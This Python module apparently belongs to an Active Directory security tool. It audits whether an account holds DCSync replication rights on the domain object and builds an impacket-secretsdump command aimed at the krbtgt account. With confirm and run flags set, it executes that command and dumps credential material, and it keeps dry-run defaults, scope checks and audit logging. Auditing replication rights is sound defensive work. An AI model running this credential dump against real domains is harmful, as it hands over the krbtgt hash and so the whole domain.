"""DCSync rights auditing and plan/execute helper.

DCSync relies on the domain object's ACL granting replication extended
rights to an account (or one of its groups):

* DS-Replication-Get-Changes
* DS-Replication-Get-Changes-All
* DS-Replication-Get-Changes-In-Filtered-Set (optional)

The module checks the domain ``nTSecurityDescriptor`` for those rights for a
given actor SID (plus token groups when the directory exposes them), emits
the exact ``impacket-secretsdump`` command, and can optionally run it when
``confirm`` + ``run`` are passed. No credential dumping happens by default.
"""
from __future__ import annotations

import datetime as _dt
import logging
import shutil
import subprocess
import sys
from dataclasses import dataclass, field
from typing import Any

from .exploit import SafetyError, validate_scope_dn
from .ldap_session import LDAPSession, _escape_filter
from .security_descriptor import (
    DS_REPLICATION_GET_CHANGES,
    DS_REPLICATION_GET_CHANGES_ALL,
    DS_REPLICATION_GET_CHANGES_FILTERED_SET,
    parse_security_descriptor,
    sid_to_str,
)

log = logging.getLogger("adreach.dcsync")

REPLICATION_RIGHTS = {
    "DS_REPLICATION_GET_CHANGES": DS_REPLICATION_GET_CHANGES,
    "DS_REPLICATION_GET_CHANGES_ALL": DS_REPLICATION_GET_CHANGES_ALL,
    "DS_REPLICATION_GET_CHANGES_FILTERED_SET": DS_REPLICATION_GET_CHANGES_FILTERED_SET,
}


def realm_from_base(base_dn: str) -> str:
    parts = [p.split("=", 1)[1] for p in base_dn.split(",") if p.strip().lower().startswith("dc=")]
    return ".".join(parts).upper() if parts else "DOMAIN.LOCAL"


def _first(raw: Any) -> Any:
    if isinstance(raw, list):
        return raw[0] if raw else None
    return raw


@dataclass
class DCSyncPlan:
    actor_dn: str
    actor_sam: str
    actor_sid: str
    domain_dn: str
    domain_sid: str
    actor_sids: list[str] = field(default_factory=list)
    rights: dict[str, bool] = field(default_factory=dict)
    granting_trustees: dict[str, list[str]] = field(default_factory=dict)
    can_dcsync: bool = False
    command: str = ""
    summary: str = ""

    def to_dict(self) -> dict[str, Any]:
        return {
            "actor_dn": self.actor_dn,
            "actor_sam": self.actor_sam,
            "actor_sid": self.actor_sid,
            "domain_dn": self.domain_dn,
            "domain_sid": self.domain_sid,
            "actor_sids": self.actor_sids,
            "rights": self.rights,
            "granting_trustees": self.granting_trustees,
            "can_dcsync": self.can_dcsync,
            "command": self.command,
            "summary": self.summary,
        }


@dataclass
class DCSyncResult:
    plan: DCSyncPlan
    executed: bool = False
    success: bool = False
    output: str = ""
    audit: dict[str, Any] = field(default_factory=dict)

    def to_dict(self) -> dict[str, Any]:
        return {
            "plan": self.plan.to_dict(),
            "executed": self.executed,
            "success": self.success,
            "output": self.output,
            "audit": self.audit,
        }


class DCSyncExecutor:
    """Audit replication rights and optionally invoke impacket-secretsdump."""

    def __init__(
        self,
        session: LDAPSession,
        base_dn: str,
        *,
        confirm: bool = False,
        run: bool = False,
        operator: str = "unknown",
        realm: str = "",
        kdc: str = "",
        username: str = "",
        password: str | None = None,
    ):
        self.session = session
        self.base_dn = base_dn or session.base_dn
        self.confirm = confirm
        self.run = run
        self.operator = operator
        self.realm = (realm or realm_from_base(self.base_dn)).upper()
        self.kdc = kdc
        self.username = username
        self.password = password
        self.audit: list[dict[str, Any]] = []

    # --- directory helpers --------------------------------------------------
    def _record(self, result: DCSyncResult, note: str) -> None:
        entry = {
            "ts": _dt.datetime.now(_dt.timezone.utc).isoformat(),
            "operator": self.operator,
            "action": "dcsync",
            "actor_dn": result.plan.actor_dn,
            "actor_sid": result.plan.actor_sid,
            "executed": result.executed,
            "success": result.success,
            "note": note,
        }
        self.audit.append(entry)
        result.audit = entry

    def _actor_token_groups(self, actor_dn: str, actor_sid: str) -> tuple[list[str], str]:
        """Return actor SID + token group SIDs (best effort, BASE scope)."""
        sids: list[str] = [actor_sid] if actor_sid else []
        attrs = self.session.read_entry(actor_dn, ["tokenGroups", "objectSid"]) or {}
        raw_sid = _first(attrs.get("objectSid"))
        if isinstance(raw_sid, (bytes, bytearray)):
            sid = sid_to_str(bytes(raw_sid))
            if sid and sid not in sids:
                sids.insert(0, sid)
        for raw in attrs.get("tokenGroups") or []:
            if isinstance(raw, (bytes, bytearray)):
                sid = sid_to_str(bytes(raw))
                if sid and sid not in sids:
                    sids.append(sid)
        return sids, (sids[0] if sids else "")

    def _domain_entry(self) -> tuple[str, bytes, str]:
        entries = self.session.search(
            "(objectClass=domainDNS)",
            base=self.base_dn,
            attributes=["distinguishedName", "nTSecurityDescriptor", "objectSid"],
            scope="BASE",
            size_limit=1,
        )
        if not entries:
            raise SafetyError(f"domainDNS object not found at {self.base_dn}")
        attrs = dict(entries[0].entry_attributes_as_dict or {})
        domain_dn = str(getattr(entries[0], "entry_dn", self.base_dn))
        raw_sd = _first(attrs.get("nTSecurityDescriptor"))
        raw_domain_sid = _first(attrs.get("objectSid"))
        domain_sid = (
            sid_to_str(bytes(raw_domain_sid))
            if isinstance(raw_domain_sid, (bytes, bytearray))
            else str(raw_domain_sid or "")
        )
        if not isinstance(raw_sd, (bytes, bytearray)):
            raise SafetyError(
                "could not read domain nTSecurityDescriptor "
                "(the bind account needs READ_CONTROL on the domain object)"
            )
        return domain_dn, bytes(raw_sd), domain_sid

    @staticmethod
    def _matching_aces(aces: list[dict[str, Any]], sids: set[str], guid: str, label: str) -> list[str]:
        granting: list[str] = []
        for ace in aces:
            if ace.get("ace_type") != "allow":
                continue
            trustee = str(ace.get("trustee", ""))
            if trustee not in sids:
                continue
            mask = int(ace.get("mask", 0))
            object_type = str(ace.get("object_type", "")).lower()
            right = str(ace.get("right", ""))
            if object_type == guid.lower() and mask & 0x00000100:
                granting.append(trustee)
                continue
            if label in right.split():
                granting.append(trustee)
                continue
            # A plain CONTROL_ACCESS ACE (no object-type restriction) grants all
            # extended rights on the domain object, including replication rights.
            if not object_type and mask & 0x00000100:
                granting.append(trustee)
                continue
            # GenericAll on the domain object also implies the extended right.
            if mask & 0x10000000:
                granting.append(trustee)
        return sorted(set(granting))

    def plan(self, actor_identifier: str, *, actor_sid: str = "") -> DCSyncPlan:
        actor_dn = self.session.resolve_dn(actor_identifier)
        if not actor_dn or not validate_scope_dn(actor_dn, self.base_dn):
            raise SafetyError(f"actor {actor_identifier!r} not found inside authorized scope")
        domain_dn, raw_sd, domain_sid = self._domain_entry()
        sids, primary_sid = self._actor_token_groups(actor_dn, actor_sid)
        if not primary_sid:
            raise SafetyError("could not determine actor SID")
        aces = parse_security_descriptor(raw_sd)
        sid_set = set(sids)
        rights: dict[str, bool] = {}
        granting: dict[str, list[str]] = {}
        for label, guid in REPLICATION_RIGHTS.items():
            trustees = self._matching_aces(aces, sid_set, guid, label)
            rights[label] = bool(trustees)
            granting[label] = trustees
        can_dcsync = rights["DS_REPLICATION_GET_CHANGES"] and rights["DS_REPLICATION_GET_CHANGES_ALL"]
        kdc_host = (self.kdc or getattr(self.session, "server_url", "")).replace("ldap://", "").replace("ldaps://", "").split("/")[0].split(":", 1)[0]
        command = (
            f"impacket-secretsdump '{self.realm}/{actor_identifier}:<password-or-NT-hash>"
            f"@{kdc_host or '<dc-ip>'}' -just-dc-user krbtgt -dc-ip {kdc_host or '<dc-ip>'}"
        )
        actor_sam = actor_identifier.split("\\")[-1].split("@")[0]
        return DCSyncPlan(
            actor_dn=actor_dn,
            actor_sam=actor_sam,
            actor_sid=primary_sid,
            domain_dn=domain_dn,
            domain_sid=domain_sid,
            actor_sids=sids,
            rights=rights,
            granting_trustees=granting,
            can_dcsync=can_dcsync,
            command=command,
            summary=(
                f"{actor_identifier} {'can' if can_dcsync else 'cannot'} DCSync "
                f"({'Get-Changes + Get-Changes-All present' if can_dcsync else 'required rights missing'})"
            ),
        )

    def execute(self, actor_identifier: str, *, actor_sid: str = "", just_dc_user: str = "krbtgt") -> DCSyncResult:
        plan = self.plan(actor_identifier, actor_sid=actor_sid)
        result = DCSyncResult(plan=plan)
        if not plan.can_dcsync:
            result.output = (
                f"[plan-only] {plan.summary}; command would be: {plan.command}"
            )
            self._record(result, "rights-missing")
            return result
        if not (self.confirm and self.run):
            result.output = f"[dry-run] {plan.summary}; command: {plan.command}"
            self._record(result, "dry-run")
            return result
        if not self.password:
            raise SafetyError("password required to execute DCSync")
        binary = shutil.which("impacket-secretsdump")
        if binary:
            argv = [binary, f"{self.realm}/{actor_identifier}:{self.password}@{self.kdc or '127.0.0.1'}",
                    "-just-dc-user", just_dc_user, "-dc-ip", self.kdc or "127.0.0.1"]
        else:
            example = None
            for candidate in (
                "/usr/share/doc/python3-impacket/examples/secretsdump.py",
                "/usr/share/doc/impacket/examples/secretsdump.py",
            ):
                import os

                if os.path.exists(candidate):
                    example = candidate
                    break
            if not example:
                raise SafetyError("impacket-secretsdump not found on this host")
            argv = [sys.executable, example, f"{self.realm}/{actor_identifier}:{self.password}@{self.kdc or '127.0.0.1'}",
                    "-just-dc-user", just_dc_user, "-dc-ip", self.kdc or "127.0.0.1"]
        try:
            proc = subprocess.run(argv, capture_output=True, text=True, timeout=120)
        except Exception as exc:  # pragma: no cover - environment dependent
            result.executed = True
            result.output = f"error running secretsdump: {exc}"
            self._record(result, "spawn-error")
            return result
        result.executed = True
        result.success = proc.returncode == 0
        combined = (proc.stdout or "") + (proc.stderr or "")
        # Never echo the supplied password back into the audit output.
        combined = combined.replace(self.password, "<redacted>")
        result.output = combined.strip()[-4000:]
        self._record(result, "executed" if result.success else "failed")
        return result
